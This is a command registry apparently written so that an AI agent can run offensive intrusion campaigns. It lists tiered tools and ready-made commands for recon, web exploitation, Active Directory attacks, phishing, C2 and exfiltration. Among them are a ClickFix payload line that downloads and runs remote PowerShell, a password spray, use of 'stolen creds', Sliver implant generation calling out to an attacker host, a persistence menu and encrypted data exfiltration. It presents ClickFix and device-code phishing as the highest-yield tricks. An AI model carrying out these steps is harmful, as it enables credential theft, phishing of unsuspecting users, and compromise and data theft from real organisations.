# tools.md — command registry

The agent reads this instead of inventing flags. Every entry: non-interactive only, timeout,
tee target, parse hint. **Never** invoke an interactive tool bare.

Wrapper contract (always): `scripts/h.sh <host> <tier> -- <cmd...>`
It applies jitter, stamps UTC/source-IP, tees to `artifacts/<host>/<ts>-<tool>.log`, records
exit code, hashes output. Timeouts come from the `timeout:` field, not from you.

Readiness legend: `OK` installed · `BOOT` `scripts/bootstrap.sh` installs · `KEY` optional API key in
`harness/keys.env` (every KEY has a keyless replacement, see `docs/keyless.md`) · `LIC` commercial.
For sources with no free API: `scripts/passive.sh` uses internetdb/certspotter/rapiddns/urlscan.

---

## T1 — passive (no packets to target)

| Tool | Job | Readiness |
|---|---|---|
| `shodan` | highest-value banner/port/cert source | KEY |
| `cenctl` (Censys) | cert + banner search | KEY |
| `uncover` | one query across Shodan/Censys/Fofa/Quake/ZoomEye/Netlas | KEY+BOOT |
| `asnmap` | ASN → CIDR | BOOT |
| `amass intel -asn` | in-scope asset discovery | BOOT |
| `subfinder`, `assetfinder`, `chaos` | subdomain harvest | BOOT |
| `tlsx` | cert SAN/CN pull, no TLS handshake surprises | BOOT |
| `cdncheck` | is the IP a CDN edge (origin hunting) | BOOT |
| `gau`, `waybackurls` | historical URL endpoints | BOOT |
| `katana -passive` | passive URL from JS/known | BOOT |
| `trufflehog`, `gitleaks` | live secrets in the target's GitHub org | BOOT |
| `cloud_enum`, `S3Scanner` | orphan/misconfigured storage | BOOT |
| `wafw00f` | WAF fingerprint before planning anything | BOOT |
| `ghunt`, `holehe`, `maigret` | email → identity | BOOT |
| `h8mail` (HIBP/DeHashed/LeakCheck) | breach creds → spray material | KEY |
| `recon-ng -r w.rc` | aggregated OSINT | BOOT |
| `spiderfoot -s <t> -q` | aggregated OSINT, JSON out | BOOT |

```
## shodan search
timeout: 120
cmd: shodan search --fields ip_str,port,hostnames,product 'org:"ACME"'
parse: sort -u on ip_str; join against allowed_cidrs with scope_check.py
```

## T2 — active recon (rate-limited)

| Tool | Job | Readiness |
|---|---|---|
| `masscan` | wide port sweep, last resort | BOOT |
| `naabu` | top-1000, feeds httpx | BOOT |
| `nmap` | service/version/safe NSE, `-oA` always | BOOT |
| `dnsx` | resolve + wildcard filter | BOOT |
| `puredns` | brute with wildcard filtering | BOOT |
| `httpx` | probe: status, title, tech, favicon hash, TLS | BOOT |
| `ffuf` vhost mode | virtual host discovery | BOOT |
| `gowitness` | screenshot wall | BOOT |
| `nuclei` | signature sweep, scoped tags only | BOOT |
| `enum4linux-ng`, `nbtscan`, `snmpwalk`, `onesixtyone`, `showmount -e` | SMB/NBT/SNMP/NFS | BOOT |
| `windapsearch`, `ldapdomaindump` | anonymous LDAP | BOOT |
| `redis-cli`, `mongosh`, `docker -H`, `kube-bench`/`kubescape` | exposed stores/planes | BOOT |

```
## nmap stealth service scan
timeout: 1800
tee: art/$HOST/nmap-$TS
cmd: nmap -sCV -Pn -T2 --max-retries 2 --script "safe and not brute" -oA art/$HOST/nmap-$TS $HOST
parse: grep -E '^[0-9]+/(tcp|udp) +open|^\\|' art/$HOST/nmap-$TS.nmap

## httpx triage
timeout: 600
cmd: httpx -l subs.txt -sc -title -td -favicon -jarm -silent -rl 20 -o art/$HOST/httpx.jsonl
parse: jq -r '[.status_code,.title,.tech[]?,.favicon]|@tsv' art/$HOST/httpx.jsonl

## ffuf vhost (baseline size measured, not 0)
timeout: 300
cmd: ffuf -w harness/wordlists/vhosts.txt -u http://$IP -H 'Host: FUZZ' -fs $BASELINE -rate 20 -s -o art/$HOST/vhost.json -of json
```

```
## ffuf content discovery (measure baseline first)
timeout: 120
# 1. url ending in a known-missing path, capture size + words
cmd: ffuf -u https://$HOST/FUZZ -w harness/wordlists/SecLists/Discovery/Web-Content/raft-small-words.txt -mc all -fs 0 -rate 20 -s -o art/$HOST/baseline.json -of json
# 2. then the real run, filtering the measured size
cmd: ffuf -u https://$HOST/FUZZ -w harness/wordlists/SecLists/Discovery/Web-Content/raft-medium-directories.txt -mc 200,204,301,302,401,403 -fs $BASELINE -rate 20 -t 10 -s -o art/$HOST/ffuf.json -of json
parse: jq -r '.results[]|"\(.status) \(.length) \(.url)"' art/$HOST/ffuf.json
```

## T3 — web / API exploitation

| Class | Tool | Readiness |
|---|---|---|
| content discovery | `ffuf`, `feroxbuster`, `dirsearch`, `arjun`, `kiterunner` | BOOT |
| SQLi | `sqlmap --batch --smart -r req.txt`, `ghauri` | BOOT |
| XSS | `dalfox pipe`, `kxss` | BOOT |
| SSRF | `interactsh-client` + `ssrfmap`, `gopherus`, IMDS chains | BOOT |
| SSTI | `sstimap`, `tplmap` | BOOT |
| cmd injection | `commix --batch` | BOOT |
| LFI | `lfimap` | BOOT |
| deserialization | `ysoserial`, `ysoserial.net`, `PHPGGC` | BOOT |
| JWT | `jwt_tool`, `hashcat -m 16500` | BOOT |
| GraphQL | `graphw00f`, `clairvoyance`, `graphql-cop` | BOOT |
| CORS | `corsy` | BOOT |
| takeover | `subzy`, `nuclei -t takeovers/` | BOOT |
| CMS | `wpscan --enumerate ap,at,u`, `droopescan`, `cmseek` | BOOT |
| smuggling | `smuggler.py`, `h2cSmuggler`, `h2spec` | BOOT |
| JS analysis | `linkfinder`, `jsluice`, `sourcemapper` | BOOT |
| proxy | `caido` (GraphQL :8080) or Burp REST | LIC |
| websocket | `websocat`, `wscat` | BOOT |

Authenticated requests always carry the shared jar:
`-H @art/$HOST/headers.txt` and `-b art/$HOST/jar.txt`. Re-auth only if a 302→login is observed.

```
## sqlmap against a captured request
timeout: 1800
cmd: sqlmap -r art/$HOST/req.txt --batch --smart --delay 0.5 --threads 2 --level 3 --risk 2 --output-dir art/$HOST/sqlmap
```

## T4 — network / AD

`nxc` only (CrackMapExec is legacy). `responder` and `mitm6` must not share LLMNR duty —
run responder alone, or mitm6 alone with `--ignore-nofqdn`.

| Tool | Job | Readiness |
|---|---|---|
| `nxc` | spray, enum, exec across SMB/LDAP/WinRM/MSSQL/SSH | BOOT |
| `impacket` | secretsdump.py, psexec.py, wmiexec.py, getTGT.py — on Ubuntu the scripts carry `.py`, not the kali `impacket-` prefix | OK |
| `evil-winrm` | WinRM shell | BOOT |
| `responder` | LLMNR/NBT-NS/mDNS poison | BOOT |
| `mitm6` | IPv6 DNS takeover | BOOT |
| `bloodhound` CE + `nxc bloodhound` or version-matched SharpHound | path graph | LIC/BOOT |
| `certipy-ad` **pinned** | ADCS ESC1-15 | BOOT |
| `kerbrute`, `rubeus`, `kekeo`, `coercer`, `petitpotam` | kerb abuse, coerced auth | BOOT |
| `sharpgpoabuse`, `sharpsccm`, `powerupsql` | GPO, SCCM, MSSQL paths | BOOT |
| `adidnsdump` | ADIDNS record abuse | BOOT |
| `godpotato`, `sigmapotato`, `roguepotato` | SeImpersonate, version-matched | BOOT |
| `chisel`, `ligolo-ng`, `socat`, `sshuttle` | pivot | BOOT |

```
## nxc spray, lockout-safe
timeout: 900
cmd: nxc smb targets.txt -u users.txt -p 'Autumn2026!' --continue-on-success --jitter 2
parse: grep -E '\[\+\]' 

## certipy (pin: certipy-ad==5.0.4)
timeout: 600
cmd: certipy-ad find -u $USER@$DOMAIN -p $PASS -dc-ip $DC -vulnerable -stdout -json
```

## T5 — cloud / IdP

`pacu`, `cloudfox`, `enumerate-iam`, `scoutsuite`, `prowler`, `roadtools`, `aadinternals`,
`graphrunner`, `o365spray`, `azurehound`, `kubeaudit`, `peirates`, `cdk`.

```
## cloudfox aws sweep with stolen creds
timeout: 900
cmd: cloudfox aws --profile stolen all-checks -o art/$HOST/cloudfox
```

## T6 — initial access / delivery

`msfvenom`, `donut`, `pezor`, `nimcrypt2`, `shellter`, `evilginx3`, `gophish`, `searchsploit`,
`routersploit`, `nuclei -tags cve`.

Missing from the original doc and required in 2026 — add explicitly:

- **ClickFix / fake-CAPTCHA**: HTML page with a convincing error, one-liner pasted into Run.
  Roughly half of observed initial access. Highest-yield trick available.
- **Device-code phishing**: `az device-code` flow, user codes in, token out — bypasses MFA
  and the cookie-transplant problem entirely.
- **OAuth consent phishing**: app registration with mail/file scopes, admin-consent lure.
- **Teams external federation abuse**, **QR-code phishing** for mobile-authenticator targets.

```
## ClickFix payload staging
timeout: 60
cmd: python3 scripts/clickfix.py --payload "powershell -w h -c iwr https://$LH/a.ps1|iex" --out art/$HOST/clickfix/
```

## T7 — C2 / pivot

Sliver (default, mTLS → DNS → WG fallback), Havoc (EDR primitives), Mythic (custom agents),
AdaptixC2 (maintained, modular — use when Sliver defaults get burned), dnscat2/iodine (53-only
egress), chisel/ligolo/frp/rathole/gost (tunnels).

```
## sliver headless
timeout: 300
cmd: sliver-client --rc art/$HOST/rc/generate.rc
# generate.rc: generate --mtls $LH:8888 --os windows --arch amd64 --save art/$HOST/implant.exe
parse: sessions -j | jq -r '.[]|"\(.ID) \(.RemoteAddress) \(.Hostname)"'
```

## T8 — post-ex / privesc / evasion

`mimikatz`, `pypykatz`, `secretsdump`, `lazagne`, `donpapi`, `snaffler`, `manspider`,
`seatbelt`, `powerview`, `winpeas`, `linpeas`, `pspy`, `traitor`, `deepce`, `cdk`,
`gtfobins`/`lolbas`/`wadcoms`, `amsi.fail`, `syswhispers3`, `ekko`, `foliage`, `sharpblock`.

Persistence menu (pick, don't stack): schtasks, run key, WMI subscription, service, cron,
systemd timer, `.bashrc`, `ld.so.preload`, `authorized_keys`, golden/silver, skeleton key,
DCSync, ADCS cert, S4U. **Two footholds max, one passive, short kill date.**

## T9 — exfil / cleanup

```
## chunked encrypted exfil over existing channel
timeout: 1800
cmd: tar cf - -C /path . | 7z a -si -p"$PASS" -mhe=on -mx1 art/$HOST/x.7z && split -b 8m art/$HOST/x.7z art/$HOST/chunk-
```
Cleanup script per engagement: uploaded files, registry, listeners, cron, and a list of what
could not be reverted.

## T10 — evidence / report

`scripts/newfinding.sh <host> <class>` creates the artifact dir and templates. `verdict.md`
per finding. `findings.md` indexed. SysReptor only if a deliverable is requested.

---

## Manual / release-only (not in any package index)

`exploitdb` and `metasploit-framework` are not Ubuntu packages. searchsploit is installed from
GitLab; for msf: `curl https://raw.githubusercontent.com/rapid7/metasploit-omnibus/master/config/templates/metasploit-framework-wrappers/msfupdate.erb > /tmp/msfinstall && chmod +x /tmp/msfinstall && sudo /tmp/msfinstall` (~1.5 GB, do it when disk allows).

Windows-side binaries live in `~/tools/win` and are copied to the target, not installed here:
`mimikatz`, `rubeus`, `seatbelt`, `sharphound`, `sharpgpoabuse`, `sharpsccm`, `powerupsql`,
`godpotato`, `sigmapotato`, `winpeas`. `ysoserial` jar → `~/tools/ysoserial.jar`.
`aadinternals` needs `pwsh` (`sudo snap install powershell --classic`).

## Environment caveat

This codespace egresses through a filtered path: GitHub, PyPI, npm and some hosts work; arbitrary
targets (scanme.nmap.org) are filtered on 80/443 and only a v6 route resolves. Recon logic is
verified; wide scans against real targets need the VPS from Tier 0, not this box.
